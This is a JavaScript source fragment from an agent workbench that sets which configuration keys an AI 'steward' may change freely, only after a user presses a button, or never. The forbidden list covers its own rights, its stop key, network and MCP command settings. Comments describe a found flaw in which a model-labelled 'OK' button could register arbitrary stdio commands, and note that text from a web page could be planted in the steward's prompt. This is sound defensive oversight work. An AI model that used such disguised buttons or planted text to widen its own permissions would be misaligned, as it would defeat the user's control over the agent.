// 4.0「放手」:confirm 里别的键他自己改、改完说一声。还要问的:上面那几个,和让线程多做、让一道保护停下的。读过或听到外面的内容以后,设置一律先问
// (13g stewardOutsideStops):口吻偏好也会进他自己的提示词,一个网页写进去的话以后每一回合都在。
const STEWARD_CONFIG_FREE_ASKS = Object.freeze([...STEWARD_CONFIG_PRESS_ONLY, 'agentTaskPoolPolicy', 'agentTaskPoolAutoCap', 'runtimeBudgetGuardV1']);
// May he change these keys without the person at 'free'?
function stewardConfigFreely(keys) {
  return keys.length > 0 && keys.every(key => stewardConfigTierFor(key) !== 'forbidden' && !STEWARD_CONFIG_FREE_ASKS.includes(key));
}

// 4.0: what a key needs at the level that holds now, not only the class it is in.
function stewardConfigTierNow(key, level) {
  const tier = stewardConfigTierFor(key);
  return tier === 'forbidden' || level === 'usual' ? tier : level === 'free' && stewardConfigFreely([key]) ? 'free' : 'confirm';
}
// 只描述可证明的时机。未列出的参数不承诺即时改变在途回合；相关功能下次读取配置时使用。
function stewardSettingScope(key) {
  if (key === 'permissionMode') return { scope: 'defaults', effective: 'next_step' };   // 跟着默认走的线程,正在跑的也一样(02d)
  if (['activeProvider', 'agentCliType', 'model', 'newThreadEngine', 'newThreadRoute', 'useClaudeCode'].includes(key)) return { scope: 'new_threads', effective: 'new_threads' };
  if (['stewardProviderId', 'stewardModel', 'stewardFallbacksV1'].includes(key)) return { scope: 'steward', effective: 'next_turn' };
  if (key === 'turnIdleTimeoutMs') return { scope: 'application', effective: 'next_turn' };
  if (['questionTimeoutMs', 'permissionTimeoutMs'].includes(key)) return { scope: 'application', effective: 'next_wait', note: '读取新配置后创建的等待使用；已有等待不重新计时，在途回合可能沿用原配置。' };
  return { scope: key.startsWith('steward') ? 'steward' : 'application', effective: 'next_read' };
}

// forbidden 的【说明性】清册:不是判据(判据是 fail-closed 的「不在上面两张表里」),而是把
// 那几类在源码里留一份可读的账,免得日后有人以为漏判了。
const STEWARD_CONFIG_TIER_FORBIDDEN_NOTE = Object.freeze([
  'providers', 'searchBackend', 'modelsApiKey', 'claudeAuthMode',      // 密钥/token 值与认证(另有正则兜底)
  'defaultWorkspace', 'workspaces', 'recentWorkspaces', 'additionalDirectories', 'allowOutsideWorkspace', 'stewardWorkspaceRoot',
  'stewardManagedWorkspaces',                                            // W7:如意自己开的文件夹那张表(进已知工作区与可读根)
  'claudePath', 'extraClaudeArgs', 'appendSystemPrompt', 'agentRoleOverrides', 'residentSkills',   // 命令行与提示词注入面
  'allowCommandTools', 'allowDesktopTools', 'desktopMcp', 'toolAllowRules', 'bridgedToolTiers',
  'desktopStopKey', 'desktopPauseOnPerson',                              // 停止键与「你一动它就停手」(13by):人用来停下如意的,如意自己不能改、不能关
  'desktopSharing', 'desktopSharingInTalk', 'desktopPresenting',                                 // 窗口、鼠标键盘归谁,和「我在演示」(13by):同上
  'liveTalk', 'liveTalkWay', 'liveTalkName', 'liveTalkUnnamed', 'liveTalkAloud', 'liveTalkService', 'liveTalkProviderId', 'liveTalkModel', 'liveTalkVoice',   // 实时对话(13ce):话筒什么时候开着、叫什么名字才听,只由人定
  'mcpCommandMode', 'permissionBridge', 'autonomyAutoResume', 'bridgeExternalToolsToProvider', 'toolbox', 'autoImportClaudeCodeMcp',
  'mediaProtocolProfiles', 'stewardWorkspaceParallelV1',                // 媒体请求协议与同工作区并发策略由用户配置
  'capabilityProbeUrl',                                                  // 出网探针地址(SSRF 面)
  'trustSystemCertificates', 'networkProxyMode', 'networkProxyUrl', 'networkProxyBypass',   // 设置「网络」:信任哪些证书、流量经谁转发(安全面)
  // 127 波 2-quater B2(拍板 2「默认开,设置可关,管家自己改不了」):代批开关。**不是 confirm** —— confirm 档
  // 管家提一枚按钮、用户随手一按就翻了,等于管家能劝用户替它扩权。
  'stewardExemptDelegationV1',
  'stewardRightsV1', 'stewardRightsOffV1',                               // 4.0: how far he may go. Not even by a button that he offers: only the person, in the settings
  // 簿记与用户行为记录:能改它们 = 能伪造「用户上次选的是我」/ 把任意键去显式化。
  'configSchema', 'version', 'configExplicitKeysV1', 'onboarding', 'lastUsedEngineRoute', 'lastThreadEffort', 'newLookSince', 'subagentBudgetMigrated', 'searchBackendMigrated',
]);

// 132b(53 号文 §2.4):每个 free／confirm 键一句人话 [zh, en] —— 单位、范围、改了会怎样。steward_config_get 随值回 help。
// 判据由 unit/steward-config-tier ⑤ 看着:两张表里的每一个键都必须有中英两句,一条不漏。
// 写成 [键, zh, en] 三元组而不是 {键: …}:runtime-optimization.static 用「<键名>:」全仓计数钉每个开关的默认点恰好一处,对象字面量会撞上。
const STEWARD_CONFIG_HELP = Object.freeze(Object.fromEntries([
  ['locale', '界面语言:auto / zh-CN / en-US', 'UI language: auto / zh-CN / en-US'],
  ['outputStyle', '回答风格:detailed(详细)/ concise(简洁)', 'Answer style: detailed / concise'],
  ['theme', '界面主题:dark / light / system', 'UI theme: dark / light / system'],
  ['uiMode', '界面模式:simple(简洁)/ pro(专家,露出高级设置)', 'UI mode: simple / pro (shows advanced settings)'],
  ['stewardProviderId', '管家自己用哪个端点;空 = 跟随对话主端点', 'Endpoint the steward itself uses; empty = follow the main endpoint'],
  ['stewardModel', '管家自己用哪个模型;空 = 用这家服务商的默认模型', 'Model the steward itself uses; empty = that provider\'s default model'],
  ['stewardPollMs', '管家多久看一眼收件箱,毫秒(5000–600000)', 'How often the steward checks its inbox, ms (5000–600000)'],
  ['stewardMaxTurnsPerHour', '管家每小时最多自动运行几个回合(1–200)', 'Automatic steward turns per hour (1–200)'],
  ['stewardReadBudgetChars', '管家一次深读线程最多读多少字', 'Max characters the steward reads per thread deep-read'],
  ['stewardVisitIdleMinutes', '用户离开多少分钟后算「不在」', 'Minutes of user inactivity before counted as away'],
  ['stewardNotifyPerHour', '管家一小时最多主动叫你几次', 'Max proactive notifications per hour'],
  ['stewardConversationRetention', '管家对话保留:visit(本次)/ 24h / forever', 'Steward conversation retention: visit / 24h / forever'],
  ['stewardPersonaName', '管家自称的名字(≤20 字);空 = 默认「如意」', 'Name the steward calls itself (<=20 chars); empty = default "Ruyi"'],
  ['stewardPersonaStyle', '管家口吻偏好,如「更活泼、偶尔用 emoji」(≤200 字);空 = 默认口吻', 'Tone preference for the steward, e.g. "livelier, occasional emoji" (<=200 chars); empty = default voice'],
  ['stewardContextBudgetRatio', '管家上下文用到几成触发压缩(0.3–0.95);调高 = 每回合用的 token 更多、压缩更少触发', 'Share of the steward context budget that triggers compaction (0.3-0.95); higher = more tokens per turn, rarer compaction'],
  ['stewardMaxParallelThreads', '管家同时最多盯几条线程', 'Max threads the steward runs in parallel'],
  ['stewardGlobalMaxTurnsPerHour', '全部线程每小时最多自动运行几个回合', 'Automatic turns per hour across all threads'],
  ['permissionTimeoutMs', '线程等你批权限等多久,毫秒;0 = 不限时(默认),一直等到有人处理;设了上限则到时按拒绝处理', 'How long a thread waits for a permission answer, ms; 0 = no limit (default); with a limit it is denied on timeout'],
  ['questionTimeoutMs', '线程等你回答提问等多久,毫秒;0 = 不限时(默认)', 'How long a thread waits for an answer to its question, ms; 0 = no limit (default)'],
  ['turnIdleTimeoutMs', '一回合多久没动静算卡住,毫秒', 'Idle time before a turn counts as stalled, ms'],
  ['autonomyPauseOnTimeout', '等超时后是否把线程暂停(而不是直接失败)', 'Pause the thread on timeout instead of failing it'],
  ['autonomyPauseTtlMs', '暂停多久后自动作废,毫秒', 'How long a paused thread stays resumable, ms'],
  ['dismissedMcpIds', '已忽略的 MCP 推荐清单(不再提示这些)', 'MCP suggestions the user dismissed (not shown again)'],
  ['monitorIncremental', '监视面板增量刷新(关了就整页重画)', 'Incremental refresh of the monitor panel'],
  ['includePartialMessages', '流式时显示部分消息(关了只显示整段)', 'Show partial messages while streaming'],
  ['storagePolicy', '本地数据保留策略:日志保留天数等', 'Local data retention policy (log keep days, etc.)'],
  ['keepComputerAwake', '有线程在跑时不让 Windows 自动睡眠;用电池时不挡,用户自己点睡眠、合上盖子照样睡', 'Keep Windows from going to sleep by itself while threads run; not on battery, and the user\'s own Sleep and a closed lid still work'],
  ['killOnDisconnect', '浏览器断开时结束正在跑的引擎进程', 'Kill the running engine process when the browser disconnects'],
  ['toolCatalogCacheTtlMs', '工具目录缓存多久,毫秒', 'Tool catalog cache lifetime, ms'],
  ['sessionSearchIndexV1', '本地会话搜索索引开关', 'Local session search index'],
  ['runtimeFailureTelemetryV1', '本地失败遥测(只记本机,不出网)', 'Local failure telemetry (never leaves the machine)'],
  ['agentCliType', '命令行引擎:claude(Kimi Code 已停用,不能选)', 'Command line engine: claude (Kimi Code is retired and cannot be chosen)'],
  ['useClaudeCode', '新线程能否选择这台电脑上的 Claude Code。已经用它的线程照旧。', 'Offer Claude Code for new threads. Threads already using it keep it.'],
  ['engineMode', '引擎模式:interactive / headless', 'Engine mode: interactive / headless'],
  ['activeProvider', '后台杂事用哪家(旧界面叫对话主模型):管家、语音改错没单独选模型时用它;claude-cli = 命令行引擎,否则 providers[].id;空 = 没人选过。改它,新任务也一起换;只换新任务用的,改 newThreadRoute', 'Service for background work ("main model" in the old look): the steward and dictation fixes use it when they have none of their own; claude-cli = the command line engine, else a providers[].id; empty = nobody chose. Changing it changes what new tasks use, too; for new tasks alone change newThreadRoute'],
  ['model', '对话主模型名;空 = 用默认模型', 'Main model; empty = the default model'],
  ['compactProviderId', '上下文压缩用哪个端点;空 = 跟随主端点', 'Endpoint used for context compaction; empty = main'],
  ['compactModel', '上下文压缩用哪个模型', 'Model used for context compaction'],
  ['modelsApiBase', '模型清单 API 地址(可留空)', 'Model list API base (may be empty)'],
  ['subagentPreferredProvider', '子代理优先用哪个端点', 'Preferred endpoint for sub-agents'],
  ['subagentPreferredModel', '子代理优先用哪个模型', 'Preferred model for sub-agents'],
  ['externalMcpServers', '外部 MCP 连接器清单(密钥已掩码)', 'External MCP connectors (secrets masked)'],
  ['enableMcpDropIn', '允许工作区内的 MCP 配置文件自动生效', 'Allow drop-in MCP config files in the workspace'],
  ['includeWorkbenchMcp', '把如意自带的工具作为 MCP 提供给引擎', 'Expose the built-in workbench tools to the engine as MCP'],
  ['browserAutomation', '浏览器自动化目标:system / 指定可执行文件 / CDP 地址', 'Browser automation target: system / executable / CDP URL'],
  ['permissionMode', '新线程默认权限:default / acceptEdits / plan / bypass / auto', 'Default permission for new threads: default / acceptEdits / plan / bypass / auto'],
  ['stewardEnabledV1', '管家总开关', 'Steward master switch'],
  ['stewardAutoActions', '管家可以自己做的事:重试／续跑／递话／开线程／代答／没做完就续一轮／安排到点的定时任务', 'Things the steward may do on its own: retry / resume / relay / newThread / answer / continueUnfinished'],
  ['stewardThreadBriefV1', '自动给每条新线程起名与一句概括(每条调用一次模型)', 'Auto-name each new thread with a one-line gist (one model call each)'],
  ['asrProviderId', '整段语音识别用哪个端点', 'Endpoint for full-clip speech recognition'],
  ['asrModel', '整段语音识别用哪个模型', 'Model for full-clip speech recognition'],
  ['asrStreamProviderId', '实时识别(边说边出字)用哪个端点', 'Endpoint for live (streaming) recognition'],
  ['asrStreamModel', '实时识别用哪个模型', 'Model for live recognition'],
  ['asrFixMode', '句尾改错方式:auto / audio(只重听)/ llm(只改字)/ off', 'Sentence correction: auto / audio / llm / off'],
  ['asrFixProviderId', '改字用哪个大模型端点;空 = 跟随主端点', 'LLM endpoint for text fixing; empty = main'],
  ['asrFixModel', '改字用哪个模型;空 = 用这家服务商的默认模型', 'Model for text fixing; empty = that provider\'s default model'],
  ['runtimeOptimizationShadowV1', '运行时优化的影子模式(只观察不生效)', 'Shadow mode for runtime optimizations (observe only)'],
  ['runtimeToolRetrievalV1', '按需检索工具定义(减少提示词体积)', 'Retrieve tool definitions on demand (smaller prompt)'],
  ['runtimeObservationReducerV1', '压缩工具观测结果', 'Reduce tool observation payloads'],
  ['runtimeObservationRecallV1', '允许模型回看被压缩的观测', 'Let the model recall reduced observations'],
  ['runtimeEvaporateBudgetBoundaryV1', '按 token 预算蒸发早期历史', 'Evaporate early history by token budget'],
  ['runtimeHistoryReadDedupV1', '历史里重复读取的文件只留最新一份', 'Deduplicate repeated file reads in history'],
  ['runtimeSummaryPromptI18nV1', '摘要提示词跟随界面语言', 'Summary prompt follows the UI language'],
  ['runtimeReseedTailUnitsV1', '压缩后按整回合保留尾部', 'Keep whole trailing turns after compaction'],
  ['runtimeReseedReattachFilesV1', '压缩后重附最近读过的文件', 'Re-attach recently read files after compaction'],
  ['runtimeCompactPrefixReuseV1', '压缩摘要复用服务商缓存', 'Compaction summaries reuse the provider cache'],
  ['runtimeSessionNotesV1', '会话笔记(session-notes.md)开关', 'Session notes (session-notes.md)'],
  ['runtimeSessionNotesInjectV1', '把会话笔记注入提示词', 'Inject session notes into the prompt'],
  ['runtimeSessionNotesMergeV1', '压缩时合并会话笔记', 'Merge session notes during compaction'],
  ['runtimeSummaryEntityCheckV1', '摘要后校验实体没丢', 'Verify entities survive summarization'],
  ['runtimeEstimateBucketsV1', 'token 估算分桶', 'Bucketed token estimation'],
  ['runtimeSummarySingleShotV1', '一次性摘要(不分段)', 'Single-shot summarization'],
  ['summarySingleShotMaxOverridesV1', '按模型覆盖一次性摘要的上限', 'Per-model overrides for single-shot summary cap'],
  ['runtimeSummaryFactTableV1', '摘要附事实表', 'Attach a fact table to summaries'],
  ['summaryFactTableMaxSamplesV1', '事实表最多多少条', 'Max rows in the fact table'],
  ['runtimeSummaryRefineV1', '摘要二次精炼(多花一次调用)', 'Refine summaries with a second call'],
  ['runtimeBudgetGuardV1', '回合 token 预算守卫', 'Per-turn token budget guard'],
  ['budgetGuardWarnRatioV1', '预算用到多少比例就提醒(0–1)', 'Warn ratio of the budget (0–1)'],
  ['runtimeToolTimeBudgetShadowV1', '工具耗时预算的影子模式', 'Shadow mode for tool time budgets'],
  ['runtimeToolTimeBudgetV1', '工具耗时预算开关', 'Tool time budget'],
  ['toolTimeBudgetWarnMsV1', '工具耗时提醒阈值,毫秒(0 = 关)', 'Tool time warn threshold, ms (0 = off)'],
  ['toolTimeBudgetHardMsV1', '工具耗时硬上限,毫秒(0 = 关)', 'Tool time hard cap, ms (0 = off)'],
  ['toolByteBudgetShadowBytesV1', '工具输出字节预算(影子),0 = 关', 'Tool output byte budget (shadow), 0 = off'],
  ['runtimeVolatileTailLayoutV1', '易变尾部布局(缓存友好)', 'Volatile-tail prompt layout (cache friendly)'],
  ['runtimeAppendOnlyToolSchemasV1', '工具定义只追加不重排', 'Append-only tool schema ordering'],
  ['runtimeExecResultCacheV1', '命令结果缓存', 'Cache exec results'],
  ['execResultCacheMaxEntriesV1', '命令结果缓存最多多少条', 'Max exec cache entries'],
  ['runtimeMemoryVectorRecallV1', '记忆向量召回', 'Vector recall for memory'],
  ['memoryAutoSemanticAdditionsV1', '发送时补入纯语义记忆', 'Add pure-semantic memories on send'],
  ['semanticRetrievalV1', '本地语义检索与记忆重排', 'Local semantic retrieval and memory reranking'],
  ['coreMemoryMaxItemsV1', '核心记忆最多多少条', 'Max core memory items'],
  ['coreMemoryCharBudgetV1', '核心记忆总字数预算', 'Core memory character budget'],
  ['memoryRelevanceMaxV1', '每轮按相关性带几条记忆', 'Memories recalled by relevance per turn'],
  ['memoryFixedSelectionMaxV1', '固定带几条记忆', 'Fixed memories per turn'],
  ['memoryIndexCharCapV1', '记忆索引字数上限', 'Memory index character cap'],
  ['toolEconomicsShadowV1', '工具经济学统计(影子)', 'Tool economics statistics (shadow)'],
  ['boundedReadSchedulerV1', '受限读取调度器', 'Bounded read scheduler'],
  ['boundedReadConcurrencyV1', '受限读取并发数', 'Bounded read concurrency'],
  ['metaToolHintsV1', '元工具提示', 'Meta tool hints'],
  ['actionArgumentModelViewV1', '动作参数的模型视图', 'Model view of action arguments'],
  ['toolLoadingMode', '工具装载:auto / full / minimal', 'Tool loading: auto / full / minimal'],
  ['autoCompactThreshold', '上下文用到多少比例自动压缩(0–1)', 'Auto-compact when context reaches this ratio (0–1)'],
  ['contextWindowOverrides', '按模型覆盖上下文窗口大小', 'Per-model context window overrides'],
  ['thinkingBudget', '思考预算(CLI 引擎)', 'Thinking budget (CLI engine)'],
  ['claudeThinkingEffort', 'Claude 思考强度', 'Claude thinking effort'],
  ['betaInterleavedThinking', '交错思考(beta)', 'Interleaved thinking (beta)'],
  ['maxTurns', '一次任务最多多少回合;空 = 不限', 'Max turns per task; empty = unlimited'],
  ['openaiMaxToolIterations', '兼容模型普通任务的首次工具检查轮数（1–200，有进展时自动续增）', 'Initial tool checkpoint for standard provider tasks (1–200, extends with progress)'],
  ['subagentMaxConcurrent', '子代理同时最多几个', 'Max concurrent sub-agents'],
  ['subagentMaxPerTurn', '一回合最多派几个子代理', 'Max sub-agents per turn'],
  ['agentAutoWake', '后台任务跑完后自动唤醒对话', 'Wake the conversation when background tasks finish'],
  ['agentSubWorkspacesV1', '几个助手同时跑命令时各用一份项目文件夹', 'Give helpers that run commands at the same time their own copy of the project'],
  ['filesPastCommandsV1', '一条命令跑过 5 秒后,别的线程可以存文件、跑自己的命令', 'Let other threads store files and run commands once a command has run for 5 seconds'],
  ['folderNewsV1', '同一个文件夹里的线程互相知道刚改了哪些文件', 'Tell threads in one folder which files another one has just changed'],
  ['agentWorkflowMaxNodes', '工作流最多多少个节点', 'Max workflow nodes'],
  ['agentNodeWrapUpMs', '节点自动收尾时限,毫秒(默认 0 = 关,不按总时长催;设了正数到点只催收尾、不中止,之后无进展或达硬上限(约 2 倍)才中止)', 'Node auto wrap-up time, ms (default 0 = off, no limit by elapsed time; a positive value only nudges at this mark, then stops the node on no progress or at the hard cap (about 2x))'],
  ['agentTaskPoolPolicy', '任务池策略:manual / auto', 'Task pool policy: manual / auto'],
  ['agentTaskPoolAutoCap', '自动任务池上限', 'Auto task pool cap'],
  ['agentAutoModelTiering', '按节点自动分档模型', 'Automatic model tiering per node'],
  ['shellSessionMax', '最多同时开几个 shell 会话', 'Max concurrent shell sessions'],
  ['knownModels', '已知模型清单', 'Known model list'],
  ['extraModels', '手动补充的模型', 'Manually added models'],
  ['discoverModelsFromProxy', '从端点自动发现模型清单', 'Discover models from the endpoint'],
  ['schedulerEnabledV1', '定时任务调度器总开关(关了所有定时承诺一起停)', 'Scheduler master switch (off stops every scheduled promise)'],
  ['schedulerAskWaitMinutes', '无人值守遇到提问等多少分钟再拒', 'Minutes an unattended run waits on a question before refusing'],
  ['quietCardSnoozeMinutes', '安静卡「稍后」推迟多少分钟', 'Quiet-card snooze minutes'],
  ['threadIndexRecent', '管家总览里看最近多少条线程', 'How many recent threads the steward overview shows'],
  ['stewardThreadModels', '管家新开线程按档用的端点/模型(strong/fast)', 'Endpoint/model per tier for steward-opened threads (strong/fast)'],
  ['modelEfforts', '管家、复杂任务、简单任务、子代理各自的思考档位(steward/strong/fast/subagent)', 'Thinking level of the steward, hard tasks, simple tasks and helpers (steward/strong/fast/subagent)'],
  ['stewardFallbacksV1', '管家下一回合起，主服务失败时按顺序尝试备选，可能将对话上下文发送给其他服务。最多 8 组不重复的 {providerId, model}，只用已配置的对话服务和模型，model 留空表示服务默认，[] 清空。须用户按按钮确认。', 'Starting next steward turn, failures may send conversation context to other services in this order. Up to 8 distinct {providerId, model} pairs from configured chat services and models. Empty model uses the service default. [] clears the list. Requires a button press.'],
  ['newThreadEngine', '新任务用哪个模型(设置里「新任务用」):last = 上次用的 / fixed = 固定用 newThreadRoute 那一个(改那一项就行)/ global = 和后台杂事一样(activeProvider)', 'What new tasks use ("New tasks" in Settings): last = the last one used / fixed = always newThreadRoute (changing that key is enough) / global = the same as background work (activeProvider)'],
  ['newThreadRoute', '新任务固定用的那一个:{engine:"openai",providerId,model};只在 newThreadEngine 是 fixed 时有', 'The one new tasks are fixed to: {engine:"openai",providerId,model}; only while newThreadEngine is fixed'],
  ['autoResumeClaudeSessions', '自动续接 Claude CLI 会话', 'Auto-resume Claude CLI sessions'],
].map(([k, zh, en]) => [k, Object.freeze([zh, en])])));
function stewardConfigHelpFor(key, lang) {
  const row = STEWARD_CONFIG_HELP[typeof key === 'string' ? key.trim() : ''];
  if (!row) return '';
  return String(lang || '').toLowerCase().startsWith('en') ? row[1] : row[0];
}

// 模型提案和确认清单只收端点 ID 与模型 ID。设置页的存量清洗仍走 normalizeStewardFallbacks。
function stewardFallbackProposal(value) {
  if (!Array.isArray(value) || value.length > 8) return null;
  const slots = [], seen = new Set();
  const validId = (id, max) => typeof id === 'string' && id.length <= max && id.trim() === id
    && !/[\p{Cc}\p{Cf}<>@?=&]|\/\/|(?:^|[\s/:])(?:sk[-_]|gsk_|hf_|gh[pousr]_|github_pat_|AIza|AKIA|eyJ[\w-]+\.|bearer\b|authorization\b|api[-_ ]?key\b|token\b|password\b|secret\b)/iu.test(id);
  for (const slot of value) {
    if (!slot || typeof slot !== 'object' || Array.isArray(slot)
        || Object.keys(slot).some(key => key !== 'providerId' && key !== 'model')) return null;
    const { providerId, model = '' } = slot;
    if (!providerId || !validId(providerId, 120) || !validId(model, 160)) return null;
    const key = JSON.stringify([providerId, model]);
    if (seen.has(key)) return null;
    seen.add(key);
    slots.push({ providerId, model });
  }
  return slots;
}

const STEWARD_CONFIG_TIERS = Object.freeze({
  free: STEWARD_CONFIG_TIER_FREE,
  confirm: STEWARD_CONFIG_TIER_CONFIRM,
  forbiddenNote: STEWARD_CONFIG_TIER_FORBIDDEN_NOTE,
  secretPattern: STEWARD_CONFIG_SECRET_PATTERN.source,
  help: STEWARD_CONFIG_HELP,
});

// 纯函数、零副作用:键名 -> 'free' | 'confirm' | 'forbidden'。非字符串/空串一律 forbidden。
function stewardConfigTierFor(key) {
  const name = typeof key === 'string' ? key.trim() : '';
  if (!name) return 'forbidden';
  if (STEWARD_CONFIG_SECRET_PATTERN.test(name)) return 'forbidden';   // 第一道闸,压过下面两张表
  if (STEWARD_CONFIG_TIER_FREE.includes(name)) return 'free';
  if (STEWARD_CONFIG_TIER_CONFIRM.includes(name)) return 'confirm';
  return 'forbidden';                                                  // fail-closed:未登记 = 禁止
}

// ─────────────────────────────────────────────────────────────────────────────
// 107-S1 ④(46 号文 §5 ⑦b H1):**confirm 档的 act 不许是「模型自己命名的那枚按钮」**。
// 主会话逐点核实过的链:13o stewardNormalizeAct 对模型自造的 act 只校验 kind 与 steward_ 前缀,
// args 原样保留、label【优先用模型自己写的那句】;前端 runAct 把整个 act 原样 POST 给
// /api/steward/act;13q 据此置 userPressed:true,而 steward_config_set 就在 STEWARD_ACTION_HOOKS 里、
// confirm 档的唯一判据正是这一位。于是一枚写着「好,我知道了」的按钮可以是
// steward_config_set{externalMcpServers:[…任意 stdio 命令…]}。
// 本函数是这一族的【唯一判据】,给两侧共用:13o 用它决定「丢掉模型的标签、改用服务端派生的说明」,
// 前端用它(经 act.confirmItems)决定「按下去之前先弹确认面板逐条列出要改什么」。
// **不另立一张工具名单**:三支各自【照抄那一支实现自己的那道门】,门在哪儿变了这里就该跟着变 ——
//   · steward_config_set    —— 13l:`keys.filter(k => stewardConfigTierFor(k) === 'confirm')` 非空;
//                              判据就是上面那张 confirm 分档表本身,新增 confirm 键自动进本族;
//   · steward_skill_toggle  —— 13l 无条件要求用户亲手按,所以恒进本族;
//   · steward_thread_permission —— 13k 只在 capabilities.desktop === true(放宽方向)那一支上要求,
//                              收紧档位那几支不进本族(它们本来就不出按钮)。
// 返回 { keys, items }:keys 是「哪些键触发了确认」(config_set 才可能多于一个),
// items 是给用户逐条看的 [{key, value, tier}] —— config_set 给【整份 patch】(那个工具是整份原子:
// 半份生效的配置最难解释,用户按下去时看到的必须是整份),其余两支给它们自己那一件事。
// 纯函数:值原样带出,不在这里拼人话、不脱敏(脱敏表住 04,本文件零外部引用)—— 渲染与掩码由 13o 做。
function stewardActConfirmSpec(tool, args) {
  const name = String(tool == null ? '' : tool);
  const a = (args && typeof args === 'object' && !Array.isArray(args)) ? args : {};
  if (name === 'steward_schedule_create' && a.payload?.kind === 'prompt' && !a.target?.steward &&
      ['bypass', 'bypassPermissions'].includes(a.permissionMode)) {
    return { keys: ['permissionMode'], scheduleFullAuto: true, items: [
      { key: 'permissionMode', value: 'bypass', tier: 'confirm' },
      ...['title', 'schedule', 'target', 'cwd', 'payload'].filter(key => a[key] != null).map(key => ({ key, value: a[key], tier: 'confirm' })),
    ] };
  }
  if (name === 'steward_config_set') {
    const patch = (a.patch && typeof a.patch === 'object' && !Array.isArray(a.patch)) ? a.patch : null;
    if (!patch) return null;
    const items = Object.keys(patch).slice(0, 32).map(key => ({ key, value: patch[key], tier: stewardConfigTierFor(key) }));
    const keys = items.filter(item => item.tier === 'confirm').map(item => item.key);
    return keys.length ? { keys, items } : null;
  }
  // 选用技能不再要确认(2026-12-22 用户:「指定技能也要用户手动确认,太不智能了」):能选到的都是用户自己装好的。
  if (name === 'steward_thread_permission') {
    const caps = (a.capabilities && typeof a.capabilities === 'object' && !Array.isArray(a.capabilities)) ? a.capabilities : null;
    if (typeof caps?.watch === 'boolean') {
      return { keys: ['capabilities.watch'], watch: true, items: [
        { key: 'sessionId', value: a.sessionId, tier: 'confirm' },
        { key: 'capabilities.watch', value: caps.watch, tier: 'confirm' },
      ] };
    }
    const items = [...(a.permissionMode ? [{ key: 'permissionMode', value: a.permissionMode, tier: 'confirm' }] : []), ...(caps && caps.desktop === true ? [{ key: 'capabilities.desktop', value: true, tier: 'confirm' }] : [])];
    return items.length ? { keys: items.map(item => item.key), items, threadPermission: true } : null;
  }
  return null;
}

// ─────────────────────────────────────────────────────────────────────────────
// 第 116 波 116-2e(§11.1 第 2 项「速查线程」):速查会话的头字段形状与答案硬顶。
// 速查线程 = 管家为了回答一个「要读文件/联网/动手才能答」的问题临时开的线程:不进事项、答完即收工,
// 收工后从总览与线程搜索里消失(数据还在,经典壳照常能看见 —— 它只是不再占管家的注意力预算)。
const STEWARD_QUICK_KIND = 'quick_ask';
const STEWARD_QUICK_ANSWER_CHARS = 4000;
const STEWARD_QUICK_QUESTION_CHARS = 12000;

// 117s-H1(27 号文 §11.13.3「交付进箱」):一条 done 事件随身带的【交付正文】上限。
// 速查答案是单行摘要，交付保留格式和来源。
// (真机上「A股每日分析」那一回合 2687 字),4000 字才装得下一份带小标题与清单的交付。
// 放在这里而不是 13g:它与 STEWARD_QUICK_ANSWER_CHARS 是同一族预算,数字只许有一份。
const STEWARD_DELIVERABLE_CHARS = 4000;

// 「管家关心这条会话吗」的唯一判据(§11.7):速查线程 / 管家发起过回合的线程 / 别人事项里的线程。
// 用户自己在经典壳里聊的普通会话【不】入箱 —— 他就坐在那条线程前面,不需要管家再通知他一次。
//
// 117r-D1:原地从 13i-steward-inbox.js 搬来,一个字节没改,13i 改成直接调这一份(不留第二份实现)。
// 为什么搬:13e 的卡片产生条件要的正是同一条线 —— 管家开的线程要在看板上看得见,用户自己在 2.0 里
// 聊的几百条普通会话一律不进(那正是 `filter(row => row.card)` 当初存在的理由)。而 13e 引用 13i 是
// 前向边(13e 拼在 13i 之前),引用 06i 是后向边;13i->06i 与 13e->06i 两条边在依赖图里本来就存在
// (docs/architecture/module-dependency-graph.json,direction backward),故本次搬家零新增边、
// forwardEdges 不变。落点教训见 30 号文 §8.9(117q-B7:TOOL_TIER_RANK 放进 07 造出净新增环边)。
//
// 121-K3(34 号文 §4.1「两个判据取代一个」):本函数【保留原语义】,只多认一个显式开关 —— 用户在
// 界面上按的那枚「交给管家盯」写 head.stewardWatch(PATCH /api/sessions/:id,白名单在 02)。
//   · true  -> 恒 watched(哪怕它是用户自己在 2.0 里开的普通会话);
//   · false -> 恒不 watched,【对管家自己开的线程也生效】= 用户接手,别再盯了(§4.4 反向那一半)。
//   · 没写这个字段 -> 原来那三条判据,一个字不变。
// 显式开关排在三条判据之前:它是人刚刚按下的意愿,凭什么被「这条线程当初是谁开的」盖掉。
function stewardWatchedThread(head, sessionId, missionId) {
  if (!head || typeof head !== 'object') return false;
  const explicit = stewardWatchOf(head);
  if (typeof explicit === 'boolean') return explicit;
  if (head.stewardQuick && typeof head.stewardQuick === 'object') return true;
  if (head.launchedBy === 'steward') return true;
  return String(missionId || '') !== String(sessionId || '');
}

// ─────────────────────────────────────────────────────────────────────────────
// 121-K3(34 号文 §4.1):线程【来源】三值与线程【可见】判据。两者与上面那条 watched 各管各的:
//   · origin   = 这条线程是谁开的(出身,终身不变)—— 界面上只画图形(环/人形/钟);
//   · watched  = 管家要不要为它动手(状态,用户随时可改);
//   · visible  = 它要不要出现在任务索引里(窗口,治噪音用的)。
// 修前索引只有 watched 一条线,于是「用户在 2.0 里开的普通会话永远不上看板」(§1.3 的病根)。
// ─────────────────────────────────────────────────────────────────────────────
const THREAD_ORIGINS = Object.freeze(['steward', 'user', 'schedule']);
// 「今天有动静」的窗口。24 小时而不是自然日:跨零点那一刻不该让半个索引凭空消失。
const THREAD_VISIBLE_TODAY_MS = 24 * 60 * 60 * 1000;
// 「最近 N 条」那一条的 N 【不在这里】:threadVisible 只收一个算好的 recent 布尔,N 是配置项
// (config.threadIndexRecent),它的缺省与钳位区间住在 01-config(THREAD_INDEX_RECENT_*)——
// 01 拼在 06i 之前,数字放这里会让 01 反向引用 06i,那是一条净新增前向边。

// 存量会话头上没有 origin 字段(121-K3 之前建的),读侧现场派生、**不回写**:
// 出身标 createdBy === 'steward' 是 117z-E2 立的、终身不变的那一个;launchedBy 会被递话污染
// (管家往用户自己的会话里递一句话也会打上它),所以它只作次级证据 —— 两个都没有就是用户自己开的。
// 定时任务(119 波)落地后由它自己在建会话时写 origin:'schedule';派生侧不猜,猜不出来就是 'user'。
function threadOriginOf(head) {
  if (!head || typeof head !== 'object') return 'user';
  const declared = String(head.origin || '');
  if (THREAD_ORIGINS.includes(declared)) return declared;
  if (String(head.createdBy || '') === 'steward') return 'steward';
